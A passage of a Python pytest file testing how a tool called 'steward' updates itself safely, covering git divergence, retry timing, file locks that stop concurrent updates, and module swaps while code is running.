    (lab.tool_seed / "link").symlink_to("/nowhere")  # which is no reason to leave a commit
    head = pushed(lab, {"bin/steward": f"print({renewal_module.RENEWED!r})"})
    assert tick(0) == ["tool.stuck"]  # diverged
    lab.tool_origin.rename(lab.tmp / "gone")
    assert tick() == ["tool.stuck"]
    assert tick(0) == tick(0) == ["tool.stuck"] * 2  # origin gave no answer
    (lab.tmp / "gone").rename(lab.tool_origin)
    assert tick() == ["tool.stuck"] * 2  # diverged, as before
    git("reset", "--quiet", "--hard", "HEAD~", cwd=lab.tool)
    assert tick() == ["tool.stuck"] * 2 + ["tool.updated"]
    assert git("rev-parse", "HEAD", cwd=lab.tool) == head


def test_a_watcher_that_cannot_go_over_stays_on_its_code_and_tries_again_after_a_while(lab, monkeypatch):
    lock = os.open(lab.tmp / "lock", os.O_RDWR | os.O_CREAT)
    renewal = renewal_module.Renewal(None, Mock(side_effect=[project.ProjectError("gone"), None, None, None]))
    trial = Mock(side_effect=[renewal_module.Later("no answer in time"), "it does not start", *[None] * 4])
    now, tried, rests = [0], [], Mock(return_value=True)
    monkeypatch.setattr(renewal_module, "starts", trial)
    with monkeypatch.context() as full:  # no descriptor left: a look at the modules that fails is no change
        for name in ("listdir", "scandir"):
            full.setattr(os, name, Mock(side_effect=OSError(errno.ENFILE, "too many open files")))
        renewal.go(lock, lambda: False, rests)
    assert not trial.called
    monkeypatch.setattr(renewal_module, "_code", lambda: ["new"])
    monkeypatch.setattr(os, "execve", Mock(side_effect=[OSError(errno.ENOMEM, "no memory"), Execed()]))
    monkeypatch.setattr(time, "monotonic", lambda: now[0])
    handler, after = signal.getsignal(signal.SIGTERM), renewal_module.RETRIED
    # At 2 * after, the project does not resolve; at 3 * after, no exec
    for now[0] in (0, after - 1, after, 2 * after - 1, 2 * after, 3 * after - 1, 3 * after, 4 * after - 1):
        renewal.go(lock, lambda: False, rests)
        tried.append(trial.call_count)
        assert rests.call_args.args == (False,)  # it stays, so it holds nothing back
        assert signal.getsignal(signal.SIGTERM) == handler and not os.get_inheritable(lock)
    assert tried == [1, 1, 2, 2, 3, 3, 4, 4]  # neither at once nor never
    now[0] = 4 * after
    monkeypatch.setattr(renewal_module, "_code", Mock(side_effect=[["edited"], *[["half an edit"]] * 3]))
    renewal.go(lock, lambda: False, rests)  # saved during the trial, which so says nothing of it
    assert trial.call_count == 5 and rests.call_args.args == (False,)
    with pytest.raises(Execed):  # once that passed its own, at once
        renewal.go(lock, lambda: False, rests)
    signal.signal(signal.SIGTERM, handler)
    os.close(lock)


def test_two_projects_never_update_the_tool_at_once(lab, launcher, watching):
    sync(lab)
    busy, overlapped = lab.tmp / "busy", lab.tmp / "overlapped"
    script = f'mkdir "{busy}" || touch "{overlapped}"\nsleep 1\nrmdir "{busy}"\n'
    write_script(lab.tool_seed / "install", f'{script}git rev-parse HEAD >> "{lab.installs}"')
    head = pushed(lab, {})
    records = [root / "local" / "installed" for root in (lab.root, lab.taker)]
    _ = [watching("tool", root, launcher=(launcher,)) for root in (lab.root, lab.taker)]
    soon(lambda: all(each.exists() and each.read_text() == f"{head}\n" for each in records), "both installs")
    assert installs(lab) == [head, head] and not overlapped.exists()


def updating(action):
    """The Python that runs the launcher its arguments name, and `action` once that has loaded steward and its
    command starts (`cli.main`), with `code` the directory of the checkout's modules."""
    return f"""
import pathlib, runpy, sys

def update(frame, event, arg):
    if event == "call" and frame.f_code.co_name == "main" and frame.f_globals["__name__"] == "steward.cli":
        sys.setprofile(None)
        code = pathlib.Path(sys.argv[0]).parent.parent / "steward"
        {action}

del sys.argv[0]
sys.setprofile(update)
runpy.run_path(sys.argv[0], run_name="__main__")
"""


def test_a_steward_that_runs_as_the_tool_changes_goes_on_with_the_code_it_started_with(lab, launcher):
    replace = "for each in code.glob('*.py'): each.write_text('raise SystemExit(\\'the new code\\')')"
    argv = [sys.executable, "-c", updating(replace), launcher, "now"]
    done = subprocess.run(argv, cwd=lab.root, capture_output=True, text=True, timeout=WAIT)
    assert (done.returncode, done.stderr) == (0, "") and "Live lanes" in done.stdout
    assert "new code" in (lab.tool / "steward" / "now.py").read_text()


def test_a_watcher_that_loaded_the_old_code_just_before_an_update_goes_on_with_the_new(
    lab, launcher, watching
):
    # The update is whole before the watcher's first look
    (lab.tmp / "new.py").write_text(renewing(lab))
    new = f"pathlib.Path({str(lab.tmp / 'new.py')!r})"
    update = f"{new}.exists() and {new}.replace(code / 'renewal.py')"  # once: it runs again as it was started
    watcher = watching("lanes", lab.root, launcher=(sys.executable, "-c", updating(update), launcher))
    assert watcher.line().startswith("START lanes ") and watcher.line() == "NEW"
    watcher.quiet()


def test_the_tool_s_files_change_only_while_no_steward_loads_them_and_no_stop_cuts_it_short(
    lab, launcher, monkeypatch
):
    descriptor = os.open(lab.tool, os.O_RDONLY)
    try:
        fcntl.flock(descriptor, fcntl.LOCK_SH)  # as a steward that loads its code
        head = git("rev-parse", "HEAD", cwd=lab.tool)
        pushed(lab, {"more": "theirs\n"})
        monkeypatch.setattr(resume_module, "LOADING", 0.2)
        with pytest.raises(renewal_module.Later):
            resume_module._tool(lab.root)
        assert git("rev-parse", "HEAD", cwd=lab.tool) == head and not (lab.tool / "more").exists()
        fcntl.flock(descriptor, fcntl.LOCK_EX)  # as the merge
        loading = subprocess.Popen([launcher, "--version"], stdout=subprocess.DEVNULL)
        with pytest.raises(subprocess.TimeoutExpired):
            loading.wait(timeout=2)
    finally:
        os.close(descriptor)
    assert loading.wait(timeout=WAIT) == 0
    stops = []
    handler = signal.signal(signal.SIGTERM, lambda *_: stops.append(None))
    try:
        with resume_module._swapping(lab.tool):
            signal_self(signal.SIGTERM)  # `steward watch tool` and `steward resume` have one thread alone
            assert not stops
        assert stops
    finally:
        signal.signal(signal.SIGTERM, handler)
